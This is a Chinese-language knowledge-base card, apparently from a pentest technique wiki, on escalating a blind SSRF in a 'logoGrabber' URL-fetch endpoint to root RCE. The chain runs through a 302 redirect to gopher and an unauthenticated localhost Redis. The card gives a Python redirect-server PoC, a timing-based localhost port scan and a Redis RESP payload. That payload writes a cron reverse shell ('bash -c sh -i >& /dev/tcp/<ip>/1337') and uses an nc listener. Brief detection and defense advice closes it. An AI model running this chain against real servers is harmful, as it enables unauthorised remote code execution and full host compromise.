---
id: web-generic-ssrf-blind-logo-grabber-302-gopher-redis-reverse-shell
title: 盲 SSRF 升级 RCE：logo/标题抓取接口经 302 跳转 gopher 打 localhost Redis，时间差端口扫描 + Gopherus 反弹 shell
type: scenario
domain: web
path: web/generic/ssrf
technique: blind-ssrf-redirect-gopher-redis-portscan-rce
tags:
- ssrf
- gopher
- redis
- redirect
- port-scan
- blind-ssrf
- rce
- gopherus
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:38:15+08:00'
  notes: 已对照 9088 原文与 img01/02 核对：logoGrabber?url= 返回 pageTitle/pageLogo 的盲 SSRF oracle、内部子域标题泄露、直连 gopher 失败、python3 302redirect.py 跟随重定向、302 后 gopher 成功、Gopherus 支持端口清单（3306/9000/11211/6379/10050/25）、时间差扫描（开放约 500ms/关闭约 3000ms，6379 OPEN）、Redis RESP 载荷（flushall/set cron/config dir /var/lib/redis/dbfilename root/save）与原文逐字一致；img01 nc 1337 收到回连 whoami=root、img02 厂商致谢与原文一致；约 5 分钟延迟已写明。修正：原理中「写入 crontab」与原文 dir=/var/lib/redis 的表述矛盾，改为写入 cron 行并注明原文 dir 值。dedup：与 OMI 重定向 gopher 卡（目标服务/SOAP 载荷/oracle 不同）、redis inline protocol 卡与 resp 编码卡（仅载荷构造）、LyLme 时间差盲 SSRF 卡（无 gopher/RCE）均非同一链；dup-scan 无 pair。原文无版本区间，affected_versions 未设。未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-blind-logo-grabber-302-gopher-redis-reverse-shell/
draft: false
kb_aliases:
- 盲 SSRF 到 RCE
- logoGrabber SSRF
- 302 跳转 gopher 打 Redis
- 时间差端口扫描 SSRF
- Gopherus Redis 反弹 shell
---

## 一句话结论

当应用的 `logoGrabber?url=` 之类接口在服务端抓取 URL 并返回页面标题/徽标信息时，即使直接访问内网 IP 被拦（盲 SSRF，只能看到标题/图标数据），只要服务端跟随重定向且不限制跳转后的 scheme，就可以让攻击者服务器返回 302 `Location: gopher://127.0.0.1:<port>/_<编码后的 RESP 报文>`，跨协议进入 gopher；先用响应时间差扫描 localhost 端口（开放端口 ~500ms、关闭 ~3000ms），发现 6379 Redis 后，用 Gopherus 生成 Redis 写 crontab/dbfilename 的反弹 shell 报文，最终获得 root shell。

## 原理

- **盲 SSRF 的信息 oracle**：接口把 URL 的 `pageTitle`/`pageLogo` 返回给前端，即使内网内容不能直接回显，标题与图标是否存在也足以判断目标可达（原文用该 oracle 发现多个无法从公网访问的内部子域）。
- **重定向跨协议**：直接提交 `gopher://` 会被过滤器/客户端拦下并报错，但客户端跟随 302 后用 `Location` 重新解析目标，多数实现不会对每一跳重新校验 scheme。攻击者只要让自己的 HTTP 服务器返回 `Location: gopher://...`，就能把协议从 http 换成 gopher。
- **gopher 原语**：`gopher://127.0.0.1:6379/_<data>` 把 URL 解码后的 data 原样写入 TCP 连接，等于对本机 Redis 发送任意 RESP 命令，可绕开“禁止访问内部 IP”的入口校验（因为入口 URL 是攻击者的公网地址）。
- **时间差端口扫描**：请求 `http://attacker/`，攻击者按需 302 到 `gopher://127.0.0.1:<port>`；端口关闭时连接超时/重试导致响应时间长（约 3s），端口开放时 TCP 建立快（约 0.5s），据此枚举 localhost 服务。
- **Redis 到 RCE**：Gopherus 生成的 Redis 载荷通过 `flushall`、`set` 写入每分钟执行的 cron 反弹命令，再 `config set dir`、`config set dbfilename root`、`save` 落盘（原文载荷的 dir 为 `/var/lib/redis`，反弹回连延迟约 5 分钟）；或写 authorized_keys/webshell。Redis 以高权限运行时命令在主机上执行（原文最终 `whoami` 为 root）。
- **为什么有效**：整个链路中，直接的外部 SSRF 尝试被 SSRF 防护拦住，但防护只检查入口 URL 的字符串/初始请求，重定向后的 gopher 请求由服务端 HTTP 客户端在内部发起，绕过了“不能访问内网”的判定。

## 触发条件

- 存在服务端 URL 抓取接口（返回标题、图标、截图等元数据），URL 参数可控；
- 服务端 HTTP 客户端跟随 301/302，且对跳转目标的 scheme/host 不做二次校验（允许 gopher）；
- 目标 localhost 存在可未授权访问的 Redis（6379）等可经 gopher 利用的服务；
- 攻击者有一个可公网访问、能自定义 302 Location 的服务器；
- 目标可出网到攻击者的重定向服务器（或被攻击者控制的内网跳板）。

## 利用步骤

1. 侦察：在代理日志/参数发现中发现 `logoGrabber?url=` 等 URL 抓取接口，提交外部 URL 确认返回 pageTitle/pageLogo。
2. 探测内网：用该接口请求公司内部子域，若返回内网页面标题/logo，确认盲 SSRF 可达内网（直接 gopher/内部 IP 可能被拦）。
3. 验证重定向：搭建 Python 302 服务，将所有请求重定向到 Burp Collaborator；接口请求自己的服务器后确认 Collaborator 收到请求，说明跟随重定向。
4. 验证 gopher：把 302 目标改为 `gopher://collaborator`，确认 Collaborator 收到 gopher 请求，说明跨协议跳转可用。
5. 端口扫描：302 到 `gopher://127.0.0.1:<port>`，记录响应时间；遍历常见端口（3306/9000/11211/6379/10050/25），排除关闭端口的长耗时（约 3s），锁定 6379 为开放。
6. 生成 Redis 利用载荷：Gopherus `--redis` 生成反弹 shell 的 gopher URL（RESP 编码），302 Location 指向 `gopher://127.0.0.1:6379/_<payload>`。
7. 启动 `nc -lvp 1337` 监听，触发接口请求；Redis 写 crontab/dbfilename 的 `save` 完成后，反弹 shell 可能延迟数分钟（原文约 5 分钟）才回连，保持监听。
8. `whoami` 确认权限（原文 root），更新报告并清理。

## PoC

```python
# 302redirect.py：把所有 GET 重定向到指定 URL（gopher://127.0.0.1:6379/_<payload>）
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', TARGET)
        self.end_headers()

TARGET = "gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A..."
HTTPServer(('0.0.0.0', PORT), H).serve_forever()
```

```http
GET /xxx/logoGrabber?url=http://attacker-302-server/
Host: site.example.com
```

Gopherus 生成的 Redis 载荷核心（URL 解码后为 RESP）：

```text
*1\r\n$8\r\nflushall\r\n
*3\r\n$3\r\nset\r\n$1\r\n1\r\n$69\r\n\n\n*/1 * * * * bash -c "sh -i >& /dev/tcp/<ip>/1337 0>&1"\n\n\n\r\n
*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$3\r\ndir\r\n$14\r\n/var/lib/redis\r\n
*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$10\r\ndbfilename\r\n$4\r\nroot\r\n
*1\r\n$4\r\nsave\r\n
```

监听端约 5 分钟后收到 `sh-4.1# whoami` → `root`（原文验证）。

## 变体与关联

- 变体：302 目标换 gopher 打 FastCGI/MySQL/Memcached/Zabbix/SMTP（Gopherus 支持的内网服务）；也可以重定向到 `http://127.0.0.1:<port>` 打未授权管理接口。
- 变体：端口扫描 oracle 换响应体大小/错误码；`localhost`、`127.0.0.1`、`[::1]` 解析差异还可用于绕过黑名单。
- 关联：[[web-generic-ssrf-redirect-gopher-localhost-portscan-omi]]——同一“重定向进 gopher + localhost 端口扫描”链路的 OMI 版本，本卡是其 Redis/盲 SSRF 实例与时间差 oracle 变体。
- 关联：[[web-generic-ssrf-redis-inline-protocol-crlf]]、[[pentest-initial-access-redis-resp-bulk-payload-gopher-encoding]]——Redis 协议与 gopher 载荷构造细节。
- 边界：客户端禁止 gopher/禁止重定向/每跳校验时失效；Redis 有认证或绑定保护、crontab 不可写时需换利用方式；反弹延迟取决于 cron 周期。

## 检测与防御

- 检测：URL 抓取接口出现 302 后跳到非 http(s) scheme、短时间内对 localhost 大量端口的请求、出站连接 gopher 特征；日志中 `logoGrabber` 等参数指向外部域名后紧跟内网 IP。
- 防御：只允许 http/https，禁止 gopher/dict/file；禁止或限制重定向，每一跳重新校验 scheme/host/解析 IP；阻断私网/回环/链路本地地址；Redis 设置认证与 bind 限制，不以 root 运行；出站走统一 egress 代理。
